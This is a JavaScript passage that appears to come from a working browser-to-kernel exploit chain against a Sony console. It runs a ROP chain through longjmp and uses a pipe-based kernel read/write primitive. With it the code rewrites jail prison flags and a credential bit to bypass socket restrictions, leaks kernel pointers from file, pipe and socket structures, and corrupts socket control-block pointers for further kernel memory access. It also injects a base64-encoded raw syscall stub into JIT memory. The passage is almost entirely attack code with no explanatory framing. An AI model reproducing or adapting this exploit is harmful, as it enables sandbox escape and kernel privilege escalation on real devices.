p12_frame(97, 28, 2, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12DynOut += '|inet6dg0=' + stage_view.getInt32(RESULT_OFF, true);
p12_frame(97, 28, 1, 6, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12DynOut += '|inet6tcp=' + stage_view.getInt32(RESULT_OFF, true);
p12_frame(113, 28, 2, 17, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12DynOut += '|sockex=' + stage_view.getInt32(RESULT_OFF, true);
stage_view.setUint32(0x1D200, 0xffffffff, true); stage_view.setUint32(0x1D204, 0xffffffff, true);
p12_frame(135, 1, 1, 0, stage.backing + 0x1D200, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DynOut += '|pair=' + stage_view.getInt32(RESULT_OFF, true) + ':' + stage_view.getInt32(0x1D200, true) + ',' + stage_view.getInt32(0x1D204, true) + '|k1=' + k1Count;
probePost('p12esc2-sockvar', p12DynOut.slice(0, 1600));
// Read cr_prison fields and test whether PR_IP4/PR_IP6 in pr_flags block AF_INET/AF_INET6
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdPrison);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12PrisonFlags = stage_view.getUint32(p12rtOut + 0x1c, true); p12PrisonNew = p12PrisonFlags & ~0x06000000;
probePost('p12esc2-prison-raw', `prison=0x${p12fdPrison.toString(16)}|id=0x${hex32(stage_view.getUint32(p12rtOut + 0x10, true))}|ref=0x${hex32(stage_view.getUint32(p12rtOut + 0x14, true))}|uref=0x${hex32(stage_view.getUint32(p12rtOut + 0x18, true))}|flags=0x${hex32(p12PrisonFlags)}|new=0x${hex32(p12PrisonNew)}|q20=0x${p12fdReadQ(p12rtOut + 0x20).toString(16)}|q28=0x${p12fdReadQ(p12rtOut + 0x28).toString(16)}`);
stage_view.setUint32(p12rtOut, p12PrisonNew, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdPrison + 0x1cn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 4); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12PrisonWr = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-prison-wr', `wr=0x${hex32(p12PrisonWr)}|flags=0x${hex32(p12PrisonNew)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000400000004n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdPrison + 0x1cn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 4); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12PrisonRb = stage_view.getUint32(p12rtOut, true);
probePost('p12esc2-prison-rb', `flags=0x${hex32(p12PrisonRb)}|k1=${k1Count}`);
p12_frame(97, 28, 2, 17, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12PrisonSock6 = stage_view.getInt32(RESULT_OFF, true);
p12_frame(97, 2, 2, 17, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12PrisonSock4 = stage_view.getInt32(RESULT_OFF, true);
probePost('p12esc2-prison-sock', `s6=${p12PrisonSock6}|s4=${p12PrisonSock4}|k1=${k1Count}`);
stage_view.setUint32(p12rtOut, p12PrisonFlags, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdPrison + 0x1cn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 4); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-prison-restore', `wr=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|flags=0x${hex32(p12PrisonFlags)}|k1=${k1Count}`);
// Raw syscall stub via jitshm to capture raw RAX and RFLAGS (CF) for socket domains
p12RawStr = atob('QVRJifxJiwQkSYt8JAhJi3QkEEmLVCQYTYtUJCBNi0QkKE2LTCQwDwVJiUQkQJxBj0QkSEFcww==');
for (p12DumpI = 0; p12DumpI < p12RawStr.length; p12DumpI++) stage_raw[0x1A000 + p12DumpI] = p12RawStr.charCodeAt(p12DumpI);
for (p12DumpI = p12RawStr.length; p12DumpI < 0x40; p12DumpI++) stage_raw[0x1A000 + p12DumpI] = 0;
p12_frame(4, p12JxNewWfd, stage.backing + 0x1A000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12JxNewRfd, p12JxRwNum, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DynOut = '';
stage_write64(stage_view, p12JxArgOff + 0x00, 97n); stage_write64(stage_view, p12JxArgOff + 0x08, 28n); stage_write64(stage_view, p12JxArgOff + 0x10, 2n); stage_write64(stage_view, p12JxArgOff + 0x18, 17n); stage_write64(stage_view, p12JxArgOff + 0x20, 0n); stage_write64(stage_view, p12JxArgOff + 0x28, 0n); stage_write64(stage_view, p12JxArgOff + 0x30, 0n); stage_write64(stage_view, p12JxArgOff + 0x40, 0n); stage_write64(stage_view, p12JxArgOff + 0x48, 0n);
triggerK1(stage.backing + p12JxArgOff, p12JxRxNum);
p12DynOut += '|v6:rax=0x' + p12fdReadQ(p12JxArgOff + 0x40).toString(16) + ':fl=0x' + p12fdReadQ(p12JxArgOff + 0x48).toString(16);
stage_write64(stage_view, p12JxArgOff + 0x00, 97n); stage_write64(stage_view, p12JxArgOff + 0x08, 2n); stage_write64(stage_view, p12JxArgOff + 0x10, 2n); stage_write64(stage_view, p12JxArgOff + 0x18, 17n); stage_write64(stage_view, p12JxArgOff + 0x20, 0n); stage_write64(stage_view, p12JxArgOff + 0x28, 0n); stage_write64(stage_view, p12JxArgOff + 0x30, 0n); stage_write64(stage_view, p12JxArgOff + 0x40, 0n); stage_write64(stage_view, p12JxArgOff + 0x48, 0n);
triggerK1(stage.backing + p12JxArgOff, p12JxRxNum);
p12DynOut += '|v4:rax=0x' + p12fdReadQ(p12JxArgOff + 0x40).toString(16) + ':fl=0x' + p12fdReadQ(p12JxArgOff + 0x48).toString(16);
stage_write64(stage_view, p12JxArgOff + 0x00, 97n); stage_write64(stage_view, p12JxArgOff + 0x08, 1n); stage_write64(stage_view, p12JxArgOff + 0x10, 2n); stage_write64(stage_view, p12JxArgOff + 0x18, 0n); stage_write64(stage_view, p12JxArgOff + 0x20, 0n); stage_write64(stage_view, p12JxArgOff + 0x28, 0n); stage_write64(stage_view, p12JxArgOff + 0x30, 0n); stage_write64(stage_view, p12JxArgOff + 0x40, 0n); stage_write64(stage_view, p12JxArgOff + 0x48, 0n);
triggerK1(stage.backing + p12JxArgOff, p12JxRxNum);
p12DynOut += '|ux:rax=0x' + p12fdReadQ(p12JxArgOff + 0x40).toString(16) + ':fl=0x' + p12fdReadQ(p12JxArgOff + 0x48).toString(16) + '|k1=' + k1Count;
probePost('p12esc2-rawsock', p12DynOut.slice(0, 1600));
// Read ucred+0x60..0xa0, clear bit0x20 at cred+0x6f (Sony socket ENOSYS gate), test AF_INET/AF_INET6 sockets
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdFcred + 0x60n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12CredOld = stage_raw[p12rtOut + 0x0f]; p12CredNew = p12CredOld & ~0x20;
probePost('p12esc2-credsand-raw', `cred=0x${p12fdFcred.toString(16)}|q60=0x${p12fdReadQ(p12rtOut + 0x00).toString(16)}|q68=0x${p12fdReadQ(p12rtOut + 0x08).toString(16)}|q70=0x${p12fdReadQ(p12rtOut + 0x10).toString(16)}|q78=0x${p12fdReadQ(p12rtOut + 0x18).toString(16)}|q80=0x${p12fdReadQ(p12rtOut + 0x20).toString(16)}|q88=0x${p12fdReadQ(p12rtOut + 0x28).toString(16)}|b6f=0x${hex32(p12CredOld)}|new=0x${hex32(p12CredNew)}`);
stage_raw[p12rtOut] = p12CredNew;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdFcred + 0x6fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 1); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-credsand-wr', `wr=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|new=0x${hex32(p12CredNew)}|k1=${k1Count}`);
p12_frame(97, 28, 2, 17, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CredSock6 = stage_view.getInt32(RESULT_OFF, true);
p12_frame(97, 28, 2, 17, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CredSock6B = stage_view.getInt32(RESULT_OFF, true);
p12_frame(97, 2, 2, 17, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CredSock4 = stage_view.getInt32(RESULT_OFF, true);
stage_view.setUint32(0x1D100, 20, true); stage_view.setUint32(0x1D104, 41, true); stage_view.setUint32(0x1D108, 61, true); stage_view.setUint32(0x1D10C, 0, true); stage_view.setUint32(0x1D110, 0, true); stage_view.setUint32(0x1D114, 0, true);
for (p12DumpI = 0; p12DumpI < 20; p12DumpI++) stage_raw[0x1D140 + p12DumpI] = 0;
if (p12CredSock6 >= 0) { p12_frame(105, p12CredSock6, 41, 25, stage.backing + 0x1D100, 24, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CredSetM = stage_view.getInt32(RESULT_OFF, true); }
if (p12CredSock6B >= 0) { p12_frame(105, p12CredSock6B, 41, 46, stage.backing + 0x1D140, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CredSetV = stage_view.getInt32(RESULT_OFF, true); }
probePost('p12esc2-credsand-sock', `s6=${p12CredSock6}|s6b=${p12CredSock6B}|s4=${p12CredSock4}|setM=${p12CredSetM}|setV=${p12CredSetV}|k1=${k1Count}`);
stage_raw[p12rtOut] = p12CredOld;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdFcred + 0x6fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 1); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-credsand-restore', `wr=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|old=0x${hex32(p12CredOld)}|k1=${k1Count}`);
// Clear cred+0x6f bit0x20 again and keep it clear; build SDK payload_args from pipe/socket kernel pointers
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdFcred + 0x6fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_raw[p12rtOut] = p12CredNew;
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 1); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-pa-cred', `wr=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|b6f=0x${hex32(p12CredNew)}|k1=${k1Count}`);
p12KpF = 0n; p12KpFiles = 0n; p12KpPipeObj = 0n; p12KpMasterObj = 0n; p12KpMasterCnt = 0; p12KpMasterPcb = 0n; p12KpMasterInp = 0n; p12KpVictimObj = 0n; p12KpVictimCnt = 0; p12KpVictimPcb = 0n; p12KpVictimInp = 0n; p12KpTmp = 0n;
for (p12KpStep = 0; p12KpStep < 12; p12KpStep++) {
 if (p12KpStep === 0) { p12KpTarget = p12fdProc + 0x48n; p12KpLen = 8; }
 else if (p12KpStep === 1) { p12KpTarget = p12KpF; p12KpLen = 8; }
 else if (p12KpStep === 2) { p12KpTarget = p12KpFiles + 8n + 0x30n * BigInt(p12LdPipeRfd); p12KpLen = 8; }
 else if (p12KpStep === 3) { p12KpTarget = p12KpTmp; p12KpLen = 8; }
 else if (p12KpStep === 4) { p12KpTarget = p12KpFiles + 8n + 0x30n * BigInt(p12CredSock6); p12KpLen = 8; }
 else if (p12KpStep === 5) { p12KpTarget = p12KpTmp; p12KpLen = 8; }
 else if (p12KpStep === 6) { p12KpTarget = p12KpMasterObj; p12KpLen = 0x40; }
 else if (p12KpStep === 7) { p12KpTarget = p12KpMasterPcb + 0x120n; p12KpLen = 8; }
 else if (p12KpStep === 8) { p12KpTarget = p12KpFiles + 8n + 0x30n * BigInt(p12CredSock6B); p12KpLen = 8; }
 else if (p12KpStep === 9) { p12KpTarget = p12KpTmp; p12KpLen = 8; }
 else if (p12KpStep === 10) { p12KpTarget = p12KpVictimObj; p12KpLen = 0x40; }
 else { p12KpTarget = p12KpVictimPcb + 0x120n; p12KpLen = 8; }
 p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 stage_write64(stage_view, p12rtHdr + 0x00, BigInt(p12KpLen) * 0x100000001n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12KpTarget);
 p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, p12KpLen); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12KpVal = p12fdReadQ(p12rtOut);
 if (p12KpStep === 0) p12KpF = p12KpVal;
 else if (p12KpStep === 1) p12KpFiles = p12KpVal;
 else if (p12KpStep === 2) p12KpTmp = p12KpVal;
 else if (p12KpStep === 3) p12KpPipeObj = p12KpVal;
 else if (p12KpStep === 4) p12KpTmp = p12KpVal;
 else if (p12KpStep === 5) p12KpMasterObj = p12KpVal;
 else if (p12KpStep === 6) { p12KpMasterCnt = stage_view.getUint32(p12rtOut, true); p12KpMasterPcb = p12fdReadQ(p12rtOut + 0x18); }
 else if (p12KpStep === 7) p12KpMasterInp = p12KpVal;
 else if (p12KpStep === 8) p12KpTmp = p12KpVal;
 else if (p12KpStep === 9) p12KpVictimObj = p12KpVal;
 else if (p12KpStep === 10) { p12KpVictimCnt = stage_view.getUint32(p12rtOut, true); p12KpVictimPcb = p12fdReadQ(p12rtOut + 0x18); }
 else p12KpVictimInp = p12KpVal;
}
probePost('p12esc2-pa-kptr', `f=0x${p12KpF.toString(16)}|files=0x${p12KpFiles.toString(16)}|pipe=0x${p12KpPipeObj.toString(16)}|mobj=0x${p12KpMasterObj.toString(16)}|mcnt=0x${hex32(p12KpMasterCnt)}|mpcb=0x${p12KpMasterPcb.toString(16)}|minp=0x${p12KpMasterInp.toString(16)}|vobj=0x${p12KpVictimObj.toString(16)}|vcnt=0x${hex32(p12KpVictimCnt)}|vpcb=0x${p12KpVictimPcb.toString(16)}|vinp=0x${p12KpVictimInp.toString(16)}|k1=${k1Count}`);
for (p12KpStep = 0; p12KpStep < 4; p12KpStep++) {
 if (p12KpStep === 0) { p12KpTarget = p12KpMasterObj; p12KpWLen = 4; stage_view.setUint32(p12rtOut, (p12KpMasterCnt + 1) >>> 0, true); }
 else if (p12KpStep === 1) { p12KpTarget = p12KpVictimObj; p12KpWLen = 4; stage_view.setUint32(p12rtOut, (p12KpVictimCnt + 1) >>> 0, true); }
 else if (p12KpStep === 2) { p12KpTarget = p12KpMasterInp + 0x10n; p12KpWLen = 8; stage_write64(stage_view, p12rtOut, p12KpVictimInp + 0x10n); }
 else { p12KpTarget = p12KpMasterInp + 0xc0n; p12KpWLen = 4; stage_view.setUint32(p12rtOut, 0x13370000, true); }
 p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 stage_write64(stage_view, p12rtHdr + 0x00, 0n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12KpTarget);
 p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, p12KpWLen); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12KpRb = BigInt(stage_view.getUint32(RESULT_OFF, true));
}
p12KpTarget = p12KpMasterInp + 0x10n; p12KpLen = 8;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12KpTarget);
